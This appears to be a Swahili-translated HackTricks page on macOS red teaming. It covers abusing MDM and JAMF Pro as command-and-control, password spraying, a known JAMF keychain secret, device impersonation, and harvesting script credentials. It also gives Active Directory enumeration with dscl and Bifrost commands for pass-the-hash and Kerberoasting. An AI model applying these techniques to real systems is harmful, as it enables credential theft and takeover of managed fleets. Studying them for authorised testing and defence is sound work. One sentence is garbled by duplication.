# <span class="translation-source-anchor" id="macos-red-teaming"></span>Uwekaji wa Timu Nyekundu kwenye macOS

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="abusing-mdms"></span>Matumizi mabaya ya MDM

- JAMF Pro: `jamf checkJSSConnection`
- Kandji

Ukifaulu **kuiba vitambulisho vya msimamizi** ili kufikia jukwaa la usimamizi, unaweza **kuathiri kompyuta zote** kwa kusambaza programu hasidi kwenye mashine.

Kwa ajili ya kufanya majaribio ya timu nyekundu katika mazingira ya MacOS, inapendekezwa sana kuelewa jinsi MDM zinavyofanya kazi:


{{#ref}}
macos-mdm/
{{#endref}}

### <span class="translation-source-anchor" id="using-mdm-as-a-c2"></span>Kutumia MDM kama C2

MDM itakuwa na ruhusa ya kusakinisha, kuuliza au kuondoa wasifu, kusakinisha programu, kuunda akaunti za msimamizi wa ndani, kuweka nenosiri la programu dhibiti, kubadilisha ufunguo wa FileVault...

Ili kuendesha MDM yako mwenyewe, unahitaji **CSR yako isainiwe na mchuuzi**; unaweza kujaribu kuipata kupitia [**https://mdmcert.download/**](https://mdmcert.download/). Na ili kuendesha MDM yako mwenyewe kwa vifaa vya Apple, unaweza kutumia [**MicroMDM**](https://github.com/micromdm/micromdm).

Kujisajili kwenye MDM **hakufanyi** kiotomatiki cheti cha TLS cha seva ya usimamizi kuwa CA inayoaminika, wala hakutoi utambulisho wa kusaini programu. Ikiwa seva inatumia CA ya faragha, vyeti vyake vya msingi na vya kati lazima viwekwe kwenye wasifu wa usajili au wasifu tofauti wa uaminifu. Utambulisho wa mteja unaotumika kuthibitisha kwenye MDM ni cheti tofauti.<sup>[[7]](#references)</sup>

Wasifu wa usajili wa MDM uliopakuliwa (`.mobileconfig`) lazima ufunguliwe na kuidhinishwa katika **Mipangilio ya Mfumo → Jumla → Usimamizi wa Kifaa**. Kuuweka tu kwenye `.pkg` iliyosakinishwa na root au ZIP iliyofunguliwa na Safari hakutasajili Mac ya sasa kimyakimya. Tazama [tabia ya wasifu wa usanidi](../macos-auto-start-locations.md#configuration-profiles-mobileconfig).<sup>[[8]](#references)</sup>

Usajili wa Kifaa Kiotomatiki wakati wa Msaidizi wa Usanidi ni mtiririko tofauti. Tazama [usajili wa kifaa cha shirika jingine bila idhini](macos-mdm/enrolling-devices-in-other-organisations.md) kwa masharti yake tofauti ya awali.<sup>[[9]](#references)</sup>

**Wakala wa Mythic Orthrus** hutumia mbinu hii.

### <span class="translation-source-anchor" id="deploying-a-package-through-a-controlled-mdm"></span>Kusambaza kifurushi kupitia MDM inayodhibitiwa

Kwenye **Mac inayosimamiwa inayoendesha macOS 26 au matoleo mapya zaidi**, udhibiti wa huduma ya MDM huruhusu tamko la `com.apple.configuration.package` katika wigo wa mfumo.<sup>[[10]](#references)</sup> Kifurushi lazima kiwe na sahihi ambayo kifaa kinaweza kuthibitisha, lakini programu yake haihitaji sahihi tofauti ya Developer ID: Gatekeeper haikagui programu zilizosakinishwa kupitia usimamizi wa kifaa.<sup>[[11]](#references)</sup> Cheti cha TLS cha seva inayoaminika pekee hakimpatij operatori ufunguo wa faragha au matumizi ya kusaini yanayohitajika kwa sahihi ya kifurushi hicho. mwendeshaji ufunguo wa faragha au matumizi ya kusaini yanayohitajika kwa sahihi ya kifurushi hicho.<sup>[[11]](#references)[[12]](#references)</sup>

Unda kifurushi cha majaribio kilichosainiwa, hesabu digest yake, na uchapishe kifurushi hicho pamoja na plist ya `ManifestURL` kupitia HTTPS. Manifest inahitaji rasilimali moja ya `software-package` yenye URL na SHA-256 yake, pamoja na `bundle-identifier` na `bundle-version` ya kipekee.<sup>[[11]](#references)</sup> Kisha tuma tamko la kifurushi lenye URL hiyo ya manifest na `InstallBehavior.Install` iliyowekwa kuwa `Required`; kagua kipengee cha hali cha `package.list` ili kuona usakinishaji au hitilafu.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
pkgbuild --component ./Test.app --install-location /Applications --sign "Package Signing Certificate" ./Test.pkg
shasum -a 256 ./Test.pkg
```

Tamko la chini kabisa la usakinishaji unaohitajika, linalowasilishwa kupitia huduma ya MDM, linafanana na hili (badilisha URL na UUID zote mbili).<sup>[[10]](#references)</sup>

```json
{
  "Type": "com.apple.configuration.package",
  "Identifier": "11111111-1111-4111-8111-111111111111",
  "ServerToken": "22222222-2222-4222-8222-222222222222",
  "Payload": {
    "ManifestURL": "https://mdm.example.org/TestPackage.plist",
    "InstallBehavior": {"Install": "Required"}
  }
}
```

### <span class="translation-source-anchor" id="abusing-jamf-pro"></span>Kutumia JAMF PRO vibaya

JAMF inaweza kuendesha **hati maalum** (hati zilizotengenezwa na msimamizi wa mifumo), **mizigo asilia** (kuunda akaunti za ndani, kuweka nenosiri la EFI, kufuatilia faili/michakato...) na **MDM** (usanidi wa vifaa, vyeti vya vifaa...).<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="jamf-self-enrolment"></span>Kujiandikisha mwenyewe kwenye JAMF

Nenda kwenye ukurasa kama `https://<company-name>.jamfcloud.com/enroll/` uone kama wamewasha **kujiandikisha mwenyewe**. Ikiwa wamewasha, huenda **ukaombwa vitambulisho vya kuingia**.

Unaweza kutumia hati [**JamfSniper.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfSniper.py) kutekeleza shambulio la kujaribu nywila kwa wingi.

Zaidi ya hayo, baada ya kupata vitambulisho sahihi unaweza kujaribu nywila kwa nguvu dhidi ya majina mengine ya watumiaji kupitia fomu ifuatayo:

![Kutumia JAMF PRO vibaya - Kujiandikisha mwenyewe kwenye JAMF: Zaidi ya hayo, baada ya kupata vitambulisho sahihi unaweza kujaribu nywila kwa nguvu dhidi ya majina mengine ya watumiaji kupitia fomu ifuatayo](<../../images/image (107).png>)

#### <span class="translation-source-anchor" id="jamf-device-authentication"></span>Uthibitishaji wa kifaa cha JAMF

<figure><img src="../../images/image (167).png" alt=""><figcaption></figcaption></figure>

Programu ya **`jamf`** ilikuwa na siri ya kufungua hifadhi ya funguo, ambayo wakati wa ugunduzi ilijulikana kwa **kila mtu** , nayo ilikuwa: **`jk23ucnq91jfu9aj`**.<sup>[[5]](#references)</sup>\
Zaidi ya hayo, jamf **huendelea kufanya kazi** kama **LaunchDaemon** katika **`/Library/LaunchAgents/com.jamf.management.agent.plist`**

#### <span class="translation-source-anchor" id="jamf-device-takeover"></span>Utekaji wa kifaa cha JAMF

**URL** ya **JSS** (Jamf Software Server) ambayo **`jamf`** itatumia iko katika **`/Library/Preferences/com.jamfsoftware.jamf.plist`**.\
Faili hii kimsingi ina URL:

```bash
plutil -convert xml1 -o - /Library/Preferences/com.jamfsoftware.jamf.plist

[...]
	<key>is_virtual_machine</key>
	<false/>
	<key>jss_url</key>
	<string>https://subdomain-company.jamfcloud.com/</string>
	<key>last_management_framework_change_id</key>
	<integer>4</integer>
[...]
```

Kwa hiyo, mshambulizi anaweza kuweka kifurushi hasidi (`pkg`) ambacho **hubatilisha faili hii** kinaposakinishwa, na kuweka **URL kuwa kisikilizaji cha C2 cha Mythic kutoka kwa wakala wa Typhon** , ili sasa aweze kutumia JAMF vibaya kama C2.

```bash
# After changing the URL you could wait for it to be reloaded or execute:
sudo jamf policy -id 0

# TODO: There is an ID, maybe it's possible to have the real jamf connection and another one to the C2
```

#### <span class="translation-source-anchor" id="jamf-impersonation"></span>Kuiga utambulisho kwenye JAMF

Ili **kuiga mawasiliano** kati ya kifaa na JMF, unahitaji:

- **UUID** ya kifaa: `ioreg -d2 -c IOPlatformExpertDevice | awk -F" '/IOPlatformUUID/{print $(NF-1)}'`
- **Hifadhi ya funguo ya JAMF** kutoka: `/Library/Application\ Support/Jamf/JAMF.keychain` ambayo ina cheti cha kifaa

Kwa maelezo haya, **unda VM** yenye **UUID** ya maunzi **iliyoibwa** na **SIP ikiwa imezimwa**, weka **hifadhi ya funguo ya JAMF,** **unganisha kiingilia** na **wakala** wa Jamf na uibe taarifa zake.

#### <span class="translation-source-anchor" id="secrets-stealing"></span>Kuiba siri

<figure><img src="../../images/image (1025).png" alt=""><figcaption><p>a</p></figcaption></figure>

Unaweza pia kufuatilia eneo `/Library/Application Support/Jamf/tmp/` kutafuta **hati maalum** ambazo wasimamizi wanaweza kutaka kuendesha kupitia Jamf, kwa kuwa **huwekwa hapa, huendeshwa kisha huondolewa**. Hati hizi **huenda zikawa na vitambulisho**.

Hata hivyo, **vitambulisho vya kuingia** vinaweza kupitishwa kwa hati hizi kama **vigezo**, kwa hiyo utahitaji kufuatilia `ps aux | grep -i jamf` (hata bila kuwa mtumiaji wa mizizi).

Hati [**JamfExplorer.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfExplorer.py) inaweza kusikiliza faili mpya zinapoongezwa na hoja mpya za michakato.

### <span class="translation-source-anchor" id="macos-remote-access"></span>Ufikiaji wa Mbali wa macOS

Na pia kuhusu **"maalum" za MacOS** **mtandao** **itifaki**:


{{#ref}}
../macos-security-and-privilege-escalation/macos-protocols.md
{{#endref}}

## Active Directory

Katika baadhi ya hali utakuta kwamba **kompyuta ya MacOS imeunganishwa kwenye AD**. Katika hali hii unapaswa kujaribu **kuhesabu** Active Directory kama ulivyozoea. Pata **msaada** katika kurasa zifuatazo:


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}


{{#ref}}
../../windows-hardening/active-directory-methodology/
{{#endref}}


{{#ref}}
../../network-services-pentesting/pentesting-kerberos-88/
{{#endref}}

Baadhi ya **zana za ndani za MacOS** zinazoweza kukusaidia pia ni `dscl`:

```bash
dscl "/Active Directory/[Domain]/All Domains" ls /
```

Pia kuna zana zilizotayarishwa kwa MacOS ili kuhesabu AD kiotomatiki na kufanya kazi na Kerberos:

- [**Machound**](https://github.com/XMCyber/MacHound): MacHound ni kiendelezi cha zana ya ukaguzi ya Bloodhound kinachowezesha kukusanya na kuingiza uhusiano wa Active Directory kutoka kwa vifaa vya MacOS.<sup>[[2]](#references)</sup>
- [**Bifrost**](https://github.com/its-a-feature/bifrost): Bifrost ni mradi wa Objective-C ulioundwa kuingiliana na API za Heimdal krb5 kwenye macOS. Lengo la mradi huu ni kuwezesha majaribio bora ya usalama kuhusu Kerberos kwenye vifaa vya macOS kwa kutumia API asilia bila kuhitaji mifumo au vifurushi vingine kwenye kifaa lengwa.
- [**Orchard**](https://github.com/its-a-feature/Orchard): Zana ya JavaScript for Automation (JXA) ya kuhesabu Active Directory.

### <span class="translation-source-anchor" id="domain-information"></span>Taarifa za Kikoa

```bash
echo show com.apple.opendirectoryd.ActiveDirectory | scutil
```

### <span class="translation-source-anchor" id="users"></span>Watumiaji

Aina tatu za watumiaji wa MacOS ni:

- **Watumiaji wa Ndani** — Husimamiwa na huduma ya ndani ya OpenDirectory, na hawajaunganishwa kwa njia yoyote na Active Directory.
- **Watumiaji wa Mtandao** — Watumiaji wa Active Directory wa muda wanaohitaji muunganisho kwenye seva ya DC ili kuthibitishwa.
- **Watumiaji wa Simu** — Watumiaji wa Active Directory walio na nakala rudufu ya ndani ya vitambulisho vyao vya kuingia na faili.

Taarifa za ndani kuhusu watumiaji na vikundi huhifadhiwa kwenye folda ya _/var/db/dslocal/nodes/Default._\
Kwa mfano, maelezo kuhusu mtumiaji anayeitwa _mark_ huhifadhiwa katika _/var/db/dslocal/nodes/Default/users/mark.plist_ , na maelezo kuhusu kikundi cha _admin_ huhifadhiwa katika _/var/db/dslocal/nodes/Default/groups/admin.plist_.

Mbali na kutumia kingo za HasSession na AdminTo, **MacHound huongeza kingo tatu mpya** kwenye hifadhidata ya Bloodhound:<sup>[[2]](#references)</sup>

- **CanSSH** - huluki inaruhusiwa kutumia SSH kuunganisha kwenye seva pangishi
- **CanVNC** - huluki inaruhusiwa kutumia VNC kuunganisha kwenye seva pangishi
- **CanAE** - huluki inaruhusiwa kutekeleza hati za AppleEvent kwenye seva pangishi

```bash
#User enumeration
dscl . ls /Users
dscl . read /Users/[username]
dscl "/Active Directory/TEST/All Domains" ls /Users
dscl "/Active Directory/TEST/All Domains" read /Users/[username]
dscacheutil -q user

#Computer enumeration
dscl "/Active Directory/TEST/All Domains" ls /Computers
dscl "/Active Directory/TEST/All Domains" read "/Computers/[compname]$"

#Group enumeration
dscl . ls /Groups
dscl . read "/Groups/[groupname]"
dscl "/Active Directory/TEST/All Domains" ls /Groups
dscl "/Active Directory/TEST/All Domains" read "/Groups/[groupname]"

#Domain Information
dsconfigad -show
```

Maelezo zaidi katika [https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)<sup>[[3]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="computer-password"></span>Nenosiri la Computer$

Pata manenosiri kwa kutumia:

```bash
bifrost --action askhash --username [name] --password [password] --domain [domain]
```

Inawezekana kufikia nenosiri la **`Computer$`** ndani ya mnyororo wa vitufe wa Mfumo.

### <span class="translation-source-anchor" id="over-pass-the-hash"></span>Kupitisha Hashi

Pata TGT ya mtumiaji na huduma mahususi:

```bash
bifrost --action asktgt --username [user] --domain [domain.com] \
       --hash [hash] --enctype [enctype] --keytab [/path/to/keytab]
```

Baada ya kupata TGT, inawezekana kuiingiza katika kipindi cha sasa kwa kutumia:

```bash
bifrost --action asktgt --username test_lab_admin \
       --hash CF59D3256B62EE655F6430B0F80701EE05A0885B8B52E9C2480154AFA62E78 \
       --enctype aes256 --domain test.lab.local
```

### Kerberoasting

```bash
bifrost --action asktgs --spn [service] --domain [domain.com] \
       --username [user] --hash [hash] --enctype [enctype]
```

Ukiwa na tiketi za huduma zilizopatikana, inawezekana kujaribu kufikia hisa kwenye kompyuta nyingine:

```bash
smbutil view //computer.fqdn
mount -t smbfs //server/folder /local/mount/point
```

## <span class="translation-source-anchor" id="accessing-the-keychain"></span>Kufikia Mnyororo wa Vitufe

Kuna uwezekano mkubwa kwamba Mnyororo wa Vitufe una taarifa nyeti ambazo zikifikiwa bila kuibua kidokezo zinaweza kusaidia kuendeleza zoezi la timu nyekundu:


{{#ref}}
macos-keychain.md
{{#endref}}

## <span class="translation-source-anchor" id="external-services"></span>Huduma za Nje

Ushirikishwaji wa MacOS na timu nyekundu hutofautiana na ule wa kawaida wa Windows kwa kuwa kwa kawaida **MacOS imeunganishwa moja kwa moja na mifumo kadhaa ya nje**. Usanidi wa kawaida wa MacOS ni kufikia kompyuta kwa kutumia **vitambulisho vilivyosawazishwa vya OneLogin, na kufikia huduma kadhaa za nje** (kama github, aws...) kupitia OneLogin.

## <span class="translation-source-anchor" id="misc-red-team-techniques"></span>Mbinu mbalimbali za timu nyekundu

### Safari

Faili inapopakuliwa katika Safari, ikiwa ni faili "salama", **hufunguliwa kiotomatiki**. Kwa mfano, ukipakua **faili ya zip**, itafunguliwa na kubanuliwa kiotomatiki:<sup>[[1]](#references)</sup>

<figure><img src="../../images/image (226).png" alt=""><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Gone Apple Pickin': Ushirikishwaji wa Mazingira ya MacOS na Timu Nyekundu mwaka 2021 - Cedric Owens (DEF CON 29)](https://www.youtube.com/watch?v=IiMladUbL6E)
- [2] [Tunakuletea MacHound: Suluhisho la Mashambulizi ya Active Directory ya macOS](https://medium.com/xm-cyber/introducing-machound-a-solution-to-macos-active-directory-based-attacks-2a425f0a22b6)
- [3] [its-a-feature - Amri za Kuhesabu Vikoa (sawa na dscl / net / ldapsearch)](https://gist.github.com/its-a-feature/1a34f597fb30985a2742bb16116e74e0)
- [4] [Njoo Upande wa Giza, Tuna Tufaha: Kufanya Usimamizi wa macOS Uwe Mbaya](https://www.youtube.com/watch?v=pOQOh07eMxY)
- [5] [OBTS v3.0: "Mtazamo wa Mshambuliaji kuhusu Mipangilio ya Jamf" - Luke Roberts / Calum Hall](https://www.youtube.com/watch?v=ju1IYWUv4ZA)
- [6] [Kugundua Active Directory kwa kutumia Mac - its-a-feature](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)
- [7] [Apple — Kusimamia vyeti vya huduma na vifaa vya usimamizi wa vifaa](https://developer.apple.com/documentation/devicemanagement/managing-certificates-for-device-management-services-and-devices)
- [8] [Apple — Tumia wasifu wa usanidi kwenye Mac](https://support.apple.com/en-gb/guide/mac-help/mh35561/mac)
- [9] [Apple — Kupeleka wasifu wa usajili wa udhibiti wa vifaa](https://developer.apple.com/documentation/devicemanagement/deploying-device-management-enrollment-profiles)
- [10] [Apple — Tamko la kifurushi](https://developer.apple.com/documentation/devicemanagement/package)
- [11] [Apple — Kusakinisha vifurushi](https://developer.apple.com/documentation/devicemanagement/installing-packages)
- [12] [Apple — Vitambulisho](https://developer.apple.com/documentation/security/identities)
{{#include ../../banners/hacktricks-training.md}}
